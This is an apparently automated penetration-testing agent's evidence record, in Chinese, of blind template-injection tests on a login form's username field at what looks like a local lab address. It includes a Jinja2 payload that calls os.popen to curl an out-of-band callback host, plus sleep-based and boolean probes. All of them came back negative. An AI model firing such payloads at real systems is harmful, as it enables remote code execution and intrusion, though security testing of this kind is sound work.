# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## 根路径输入点盲注通道验证结论\n\n[id: oob_blind_fail]\n主体: POST /login username参数\n动作: 发送OOB探针 {{config.__class__.__init__.__globals__['os'].popen('curl http://127.0.0.1:9999/oob_test').read()}}\n观测: 响应时间21ms，状态码200，响应体1900字节与基线一致，无延迟无异常\n控制含义: OOB通道无效或Jinja2 RCE语法未被解析\n\n[id: root_blind_all_channels_negative]\n主体: POST /login username参数 (http://127.0.0.1:32789/login)\n动作: 依次测试时间盲注(sleep 3)、布尔盲注({{true}}/{{false}}/{{7*7}})、OOB盲注(curl回调)\n观测: 三种通道响应均与基线(200/1900bytes/~20ms)完全一致，无任何可区分差异\n控制含义: 当前username输入点对Jinja2 {{}}语法无SSTI反馈，需切换至password参数、其他模板语法(${}/\u003c%=%\u003e)或错误回显模式继续验证","identifier":"root_blind_channel_complete","next_movements":[{"id":"verify_blind_channel","op":"done"},{"id":"test_oob_blind","op":"done"}]}
```

